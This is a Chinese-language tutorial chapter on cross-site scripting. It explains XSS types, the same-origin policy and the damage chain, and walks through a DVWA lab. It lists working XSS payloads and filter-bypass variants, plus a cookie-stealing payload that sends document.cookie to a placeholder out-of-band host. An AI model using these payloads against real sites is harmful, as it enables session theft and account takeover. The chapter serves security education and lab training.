XSS
========================================

本节导学
----------------------------------------
本节讲跨站脚本的完整链路：从"页面把用户输入原样输出"这一行代码，到脚本在受害者浏览器里执行，再到利用执行结果拿到凭证或发起操作。目标是让你能在任何页面上判断三件事：我输入的值落在哪段 HTML 里、它会不会被当代码解析、要拿到危害还需要越过哪几道坎。前置的浏览器安全模型见 ``xss/sop``。

原理
----------------------------------------
XSS 的本质是：应用把用户输入当成 HTML 或 JavaScript 的一部分输出，浏览器无法区分"这是数据"还是"这是代码"，于是照着代码解析执行。类比：公告栏规定"任何贴上去的纸条都会自动按内容执行"，你贴了一张写着"把我旁边的档案柜打开"的纸条，公告栏就真的照做了。浏览器就是这个公告栏，它的解析器只认语法。

因果链固定为五段：输入被存储或回显 → 输出时没有按上下文编码 → 输入被 HTML 解析成标签或事件 → JavaScript 在目标站点源下执行 → 脚本以当前用户身份读取凭证、发请求、改页面。任何一段被切断，XSS 都不成立；对应的修复也都挂在这五段上（输出编码、CSP、HttpOnly、富文本白名单）。

分类与判断
----------------------------------------
按数据的来源与落点分三类，判据是"payload 存在哪里、由谁渲染"：

- 反射型：payload 在本次请求里，服务器立刻把它写回响应。判据是"刷新页面 payload 还在 URL 里，且响应体里能搜到它"。需要诱导受害者点击链接。
- 存储型：payload 进数据库，之后每次访问都执行。判据是"提交后重新进页面，不带参数也能触发"。危害最大，不需要诱导。
- DOM 型：服务器响应里没有 payload，是前端 JS 从 ``location`` 或 ``storage`` 取出来塞进 sink。判据是"查看网页源码搜不到 payload，但页面行为异常"。

补充两类：Blind XSS 是存储型的分支，payload 在后台管理页执行，你看不到回显，只能用带外平台收信（见 ``xss/classify``）；mXSS 是浏览器重新序列化 DOM 后把安全内容变成可执行内容，属于 DOM 型的变种。

危害链
----------------------------------------
从"能弹窗"到"能造成损失"，中间有三级台阶，做题时要看清楚自己站在哪一级：

1. 执行证明：``alert(1)`` 或 ``alert(document.domain)`` 能运行，仅证明解析成立。
2. 数据读取：能读到 ``document.cookie`` 说明会话凭证暴露；被 ``HttpOnly`` 挡住时转读页面内敏感数据。
3. 身份操作：以受害者身份发请求（改密码、加管理员、转账），此时危害不再依赖读凭证。

前置知识速查
----------------------------------------
同源策略。源由协议、域名、端口三者共同确定，不同源的 JS 不能读彼此的响应：

::

    http://TARGET:PORT/a  与  https://TARGET:PORT/a   不同源（协议不同）
    http://TARGET/a       与  http://TARGET:8080/a    不同源（端口不同）

Cookie 与 HttpOnly。凭证的可读性决定 XSS 的收益上限：

::

    Set-Cookie: SESSION=xxx; HttpOnly; Secure; SameSite=Lax
    # HttpOnly 意味着 document.cookie 读不到它

DOM 与 sink。前端把字符串塞进这些位置就会触发解析：

::

    element.innerHTML = data      document.write(data)
    element.outerHTML = data      eval(data)

上下文与编码。同一个字符在不同上下文里的危险程度不同：

::

    HTML 文本：< > &  需要实体编码
    属性值：  " '    需要引号内编码
    JS 字符串：' " \ </script>  需要 JS 转义

环境准备
----------------------------------------
本地起 DVWA，它把反射、存储、DOM 三型放在同一站内，难度可切换，适合做对照实验：

::

    docker run -d --name dvwa -p PORT:80 vulnerables/web-dvwa

需要带外收信时准备一个自己的接收服务（占位 OAST_DOMAIN），用来接住 ``document.cookie``。

分步实操
----------------------------------------
下面以 DVWA 为主，请求模板统一写成 ``http://TARGET/vuln/xss_r/?name=PAYLOAD``，换成你自己的靶场地址即可。

Step 1：找反射点
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：提交一个带唯一标记的普通字符串，确认它是否原样出现在响应里。

::

    ?name=zzq123test
    应看到：页面出现 zzq123test

怎么判读：在响应体里搜索这个标记，看它落在 HTML 的什么位置——标签之间、属性值里、``<script>`` 里，还是被注释包住。位置决定 payload 的形状。

坑：标记被转义成 ``&lt;`` 之类不等于安全，只说明当前上下文做了实体编码，还要看其它上下文与二次解码。

Step 2：最小 payload
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先用最朴素的标签证明解析成立，再逐步替换成目标动作。

::

    ?name=<script>alert(1)</script>
    ?name=<img src=1 onerror=alert(document.domain)>

应看到：浏览器弹窗，内容为 ``1`` 或当前域名。用 ``document.domain`` 而不是固定字符串，是为了确认执行发生在目标源下。

坑：``<script>`` 被过滤时不要立刻下结论，先试事件型标签（``img``、``svg``、``details``），见 ``xss/payload``。

Step 3：判断上下文并绕过过滤
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：按落点换 payload 形状，而不是反复换标签。

::

    # 落在属性值里：先闭合引号
    " onmouseover="alert(1)

    # 落在 JS 字符串里：先闭合字符串
    ';alert(1)//

    # 落在 href 里：换伪协议
    javascript:alert(1)

    # 关键字被过滤：大小写与拼接
    <sCrIpT>alert(1)</sCrIpT>
    <img src=x onerror=alert(1)>

应看到：任一形态弹窗即说明绕过成功；失败时看响应里 payload 被改成了什么（删掉、转义、截断），据此调整。

坑：过滤发生在客户端时（前端 JS 校验），直接改包或用代理绕过页面提交即可。

Step 4：打 Cookie
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把证明执行的 payload 换成搬运凭证的 payload，落到你能读的地方。

::

    # 最直观：弹出来
    <script>alert(document.cookie)</script>

    # 带外收信：图片请求把凭证带到自己的服务
    <script>new Image().src='http://OAST_DOMAIN/?c='+document.cookie</script>

    # 被 HttpOnly 挡住时：改读页面内的 token
    <script>alert(document.querySelector('input[name=csrf_token]').value)</script>

应看到：弹窗里出现会话值，或带外平台收到包含 ``c=`` 的请求记录。收不到时先确认 ``document.cookie`` 是否为空（HttpOnly），再确认带外域名可达。

坑：``SameSite=Lax`` 会让跨站请求不带 Cookie，别把"没收到"当成 payload 失效。

Step 5：验证与留痕
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把可复现信息记录下来，作为交付物。

::

    记录项：URL、参数、payload、上下文位置、浏览器与版本、被绕过的过滤规则

应看到：换一个浏览器或换一个账号重放，结论一致。若只在某个浏览器生效，说明命中的是解析差异，要在记录里写明。

验证与判读
----------------------------------------
成功的判据有三条：payload 在响应或运行时 DOM 里原样出现（未被转义）；浏览器确实执行了它（弹窗或带外收到请求）；执行上下文属于目标源（``document.domain`` 为目标域名）。

失败时先查三件事：落点上下文是否判错（属性里没闭合引号、RCDATA 容器没闭合）；payload 是否被服务端改写（对比提交值与响应值）；是否有 CSP 或 ``HttpOnly`` 让"执行了但拿不到东西"（看控制台报错与 ``document.cookie``）。

常见坑
----------------------------------------
- 忽略输出位置：同一个 payload 在属性里需要先闭合引号，直接贴标签不会执行。
- 存储型只测一次：提交后要重新进入页面（不带参数）才算确认持久化。
- DOM 型去源码里搜 payload：搜不到很正常，要在开发者工具里看运行时 DOM。

练习
----------------------------------------
1. 在 DVWA 低难度完成反射型与存储型各一次，记录 payload 落点位置。
2. 把 DVWA 切到中难度，写出至少两种绕过（大小写、事件标签、闭合引号）。
3. 综合题：目标对 ``<`` ``>`` 做了实体编码但不处理属性内引号，设计一条可执行的 payload。

小结
----------------------------------------
XSS 是输出没按上下文编码；判类看 payload 存在哪、由谁渲染；危害分执行、读凭证、以身份操作三级。

参考链接
----------------------------------------
- `PortSwigger: Cross-site scripting <https://portswigger.net/web-security/cross-site-scripting>`_
- `OWASP: XSS Prevention Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>`_
- `MDN: Same-origin policy <https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy>`_

本章内容
----------------------------------------
.. toctree::
   :maxdepth: 2
   :caption: 内容索引:

   classify
   harm
   sop
   csp
   source
   sink
   mitigation
   wafbypass
   trick/index
   payload
   rootkit
   ref
